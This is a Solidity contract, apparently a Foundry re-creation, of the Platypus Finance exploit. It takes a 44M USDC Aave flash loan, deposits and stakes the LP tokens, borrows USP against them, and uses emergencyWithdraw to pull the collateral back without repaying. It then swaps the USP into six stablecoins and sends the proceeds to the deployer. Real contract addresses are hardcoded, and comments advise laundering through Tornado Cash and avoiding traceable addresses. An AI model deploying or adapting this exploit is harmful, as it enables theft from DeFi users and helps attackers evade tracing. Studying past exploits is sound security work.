// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "@openzeppelin/contracts/interfaces/IERC20.sol";
// import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
// import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
// import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";

interface IAaveLendingPool {
   function flashLoan(
       address receiverAddress,
       address[] calldata assets,
       uint256[] calldata amounts,
       uint256[] calldata modes,
       address onBehalfOf,
       bytes calldata params,
       uint16 referralCode
   ) external;
}

interface IFlashLoanReceiver {
  function executeOperation(
    address[] calldata assets,
    uint256[] calldata amounts,
    uint256[] calldata premiums,
    address initiator,
    bytes calldata params
  ) external returns (bool);
}

interface platypusPool {
    function deposit(address _token, uint256 _amount, address to, uint256 _deadline) external returns (uint256 liquidty);
    function withdraw(
        address token,
        uint256 liquidity,
        uint256 minimumAmount,
        address to,
        uint256 deadline
    ) external returns (uint256 amount);
    function assetOf(address token) external view returns (address);
    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minimumToAmount,
        address to,
        uint256 deadline
    ) external returns (uint256 actualToAmount, uint256 haircut);
}

interface masterplatypusProxy {
    function deposit(uint256 _pid, uint256 _amount) external returns (uint256 reward, uint256[] memory additionalRewards);
    function getPoolId(address _lp) external view returns (uint256);
    function emergencyWithdraw(uint256 _pid) external;
}

interface IplatupusTreasury {
    struct PositionView {
        uint256 collateralAmount;
        uint256 collateralUSD;
        uint256 borrowLimitUSP;
        uint256 liquidateLimitUSP;
        uint256 debtAmountUSP;
        uint256 debtShare;
        uint256 healthFactor; // `healthFactor` is 0 if `debtAmountUSP` is 0
        bool liquidable;
    }
    function positionView(address _user, IERC20 _token) external view returns (PositionView memory);
    function borrow(IERC20 _token, uint256 _borrowAmount) external;
}

contract PlatypusAtack {

    address proposer;

    IERC20 constant USDC = IERC20(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
    IERC20 constant USP = IERC20(0xdaCDe03d7Ab4D81fEDdc3a20fAA89aBAc9072CE2);
    // IERC20 constant LP_USDC = IERC20(0xAEf735B1E7EcfAf8209ea46610585817Dc0a2E16); // Platypus USDC LP token - ok well this is technically correct but theres a more correct/robust way to get the address dynamically which I'll do now
    IERC20 constant USDT = IERC20(0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7);
    IERC20 constant USDTe = IERC20(0xc7198437980c041c805A1EDcbA50c1Ce5db95118);
    IERC20 constant BUSD = IERC20(0x9C9e5fD8bbc25984B178FdCE6117Defa39d2db39);
    IERC20 constant DAIe = IERC20(0xd586E7F844cEa2F87f50152665BCbc2C279D8d70);
    IERC20 constant USDCe = IERC20(0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664);

    address constant AAVE = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
    

    platypusPool PLATYPUS_POOL = platypusPool(0x66357dCaCe80431aee0A7507e2E361B7e2402370);
    masterplatypusProxy MASTER_PLATYPUS = masterplatypusProxy(0xfF6934aAC9C94E1C39358D4fDCF70aeca77D0AB0);
    IplatupusTreasury PLATYPUS_TREASURE = IplatupusTreasury(0x061da45081ACE6ce1622b9787b68aa7033621438);

    struct withdraw {
        address token;
        uint256 amount;
    }
    

    constructor() {
        proposer = msg.sender; // Set the proposer address to the contract deployer
    }

    function attack() external {
        // Step 1: Flash loan USDC
        IAaveLendingPool aavePool = IAaveLendingPool(AAVE);

        address[] memory assets = new address[](1);
        assets[0] = address(USDC);

        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 44_000_000e6; // 44,000,000 USDC (6 decimals)

        uint256[] memory premiums = new uint256[](1);
        premiums[0] = 0; // Set to 0 for testing, adjust as needed
        
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0; // 0 for no debt
        
        aavePool.flashLoan(
            address(this),
            assets,
            amounts,
            modes,
            address(this),
            "",
            0
        );

        console.log("PROFIT BALANCES:");
        console.log("USDC balance: ", USDC.balanceOf(address(this)));
        console.log("USDCe balance: ", USDCe.balanceOf(address(this)));
        console.log("USDT balance: ", USDT.balanceOf(address(this)));
        console.log("USDTe balance: ", USDTe.balanceOf(address(this)));
        console.log("BUSD balance: ", BUSD.balanceOf(address(this)));       
        console.log("DAIe balance: ", DAIe.balanceOf(address(this)));
        console.log("USP balance: ", USP.balanceOf(address(this)));
        //these match lets gooo

        //@ dev to improve: I think, taking from the BEanstalkAttack, the attacker should have then converted these to Weth or bidged back to mainnet
        // then unwarpped and into tornado cash.. and definitly shouldnt have used address that were linked to their real twiitter account
        // and definitly should have include a withdraw function in the attacker contract....
        
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external returns (bool) {
        // Step 2: Swap USDC for other tokens
        // Implement the swap logic here using Uniswap or any other DEX

        console.log("Executing flash loan operation");
        console.log("USDC balance: ", USDC.balanceOf(address(this)));
        console.log("initiator: ", initiator); // revisited for reverse Hack

        USDC.approve(address(PLATYPUS_POOL), amounts[0]); // Approve the Platypus pool to spend USDC
        uint256 lp_amount = PLATYPUS_POOL.deposit(address(USDC), amounts[0], address(this), block.timestamp+300); // Deposit USDC into Platypus pool
        address lpTokenAddress = PLATYPUS_POOL.assetOf(address(USDC)); //hardcoded this earlier - tehcnically correct but this is more robust
        console.log("LP Token Address: ", lpTokenAddress);

        console.log("USDC balance after deposit: ", USDC.balanceOf(address(this)));

        console.log("LP-USDC balance: ", IERC20(lpTokenAddress).balanceOf(address(this)));

        uint256 pid = MASTER_PLATYPUS.getPoolId(lpTokenAddress);
        console.log("Pool ID: ", pid);
        IERC20(lpTokenAddress).approve(address(MASTER_PLATYPUS), type(uint256).max); // Approve MasterPlatypus to spend LP tokens
        MASTER_PLATYPUS.deposit(pid, IERC20(lpTokenAddress).balanceOf(address(this))); // Stake all LP tokens in MasterPlatypus - could also use lp_amount


        IplatupusTreasury.PositionView memory position = PLATYPUS_TREASURE.positionView(address(this), IERC20(lpTokenAddress));
        console.log("Position Collateral Amount: ", position.collateralAmount);
        console.log("Position Collateral USD: ", position.collateralUSD);
        console.log("Position Borrow Limit USP: ", position.borrowLimitUSP);
        console.log("Position Liquidate Limit USP: ", position.liquidateLimitUSP);
        console.log("Position Debt Amount USP: ", position.debtAmountUSP);
        console.log("Position Debt Share: ", position.debtShare);
        console.log("Position Health Factor: ", position.healthFactor);
        console.log("Position Liquidable: ", position.liquidable);

        uint256 borrowLimit = position.borrowLimitUSP;

        PLATYPUS_TREASURE.borrow(IERC20(lpTokenAddress), borrowLimit); // Borrow USP against the LP token collateral
        console.log("USP balance after borrowing: ", USP.balanceOf(address(this)));
        console.log("USDC balance before repayment: ", USDC.balanceOf(address(this)));
        console.log("LP-USDC balance: ", IERC20(lpTokenAddress).balanceOf(address(this)));

        MASTER_PLATYPUS.emergencyWithdraw(pid); // Withdraw from MasterPlatypus without having to repay the loan
        console.log("LP-USDC balance after emergency withdraw: ", IERC20(lpTokenAddress).balanceOf(address(this)));

        IERC20(lpTokenAddress).approve(address(PLATYPUS_POOL), type(uint256).max); // Approve Platypus pool to spend LP tokens
        PLATYPUS_POOL.withdraw(address(USDC), IERC20(lpTokenAddress).balanceOf(address(this)), 0, address(this), block.timestamp+300); // Withdraw all USDC from Platypus pool
        
        
        
        //Swap all USPs to other assets
        USP.approve(address(PLATYPUS_POOL), type(uint256).max); // Approve Platypus pool to spend USP

        withdraw[] memory swaps = new withdraw[](6);
        swaps[0] = withdraw(address(USDC), 2_500_000 ether);
        swaps[1] = withdraw(address(USDCe), 2_000_000 ether);
        swaps[2] = withdraw(address(USDT), 1_600_000 ether);
        swaps[3] = withdraw(address(USDTe), 1_250_000 ether);
        swaps[4] = withdraw(address(BUSD), 700_000 ether);
        swaps[5] = withdraw(address(DAIe), 700_000 ether);

        for (uint256 i = 0; i < swaps.length; i++) {
            PLATYPUS_POOL.swap(
                address(USP),
                swaps[i].token,
                swaps[i].amount,
                0,
                address(this),
                block.timestamp
            );
        }
        console.log("remaing USP balance: ", USP.balanceOf(address(this))); // they had some leftovers
        //could do one last swap for USDC or something with remaining USP balance
        


        // PLATYPUS_POOL.swap(
        //     address(USP), 
        //     address(USDC), 
        //     2_500_000 ether, 
        //     0, 
        //     address(this), 
        //     block.timestamp
        // );
            
        // PLATYPUS_POOL.swap(
        //     address(USP), 
        //     address(USDCe), 
        //     2_000_000 ether, 
        //     0, 
        //     address(this), 
        //     block.timestamp
        // ); 

        // PLATYPUS_POOL.swap(
        //     address(USP), 
        //     address(USDCT), 
        //     1_600_000 ether, 
        //     0, 
        //     address(this), 
        //     block.timestamp
        // ); 


        // Step 3: Repay the flash loan
        for (uint256 i = 0; i < assets.length; i++) {
            uint256 amountOwed = amounts[i] + premiums[i];
            console.log("Amount owed for asset %s: %s", assets[i], amountOwed);
            console.log("balance before repayment: ", IERC20(assets[i]).balanceOf(address(this)));
            console.log(amountOwed <= IERC20(assets[i]).balanceOf(address(this)));
            IERC20(assets[i]).approve(address(AAVE), amountOwed); //could also do msg.sender but I guess that could get nasty pretty quick
        }

        return true;
    }

    function withdrawAll() external {
        require(msg.sender == proposer, "Only proposer can withdraw");
        
        // Withdraw all tokens from the contract
        USDC.transfer(proposer, USDC.balanceOf(address(this)));
        USDCe.transfer(proposer, USDCe.balanceOf(address(this)));
        USDT.transfer(proposer, USDT.balanceOf(address(this)));
        USDTe.transfer(proposer, USDTe.balanceOf(address(this)));
        BUSD.transfer(proposer, BUSD.balanceOf(address(this)));
        DAIe.transfer(proposer, DAIe.balanceOf(address(this)));
        USP.transfer(proposer, USP.balanceOf(address(this)));

        // console.log("All tokens withdrawn to proposer");
    }

}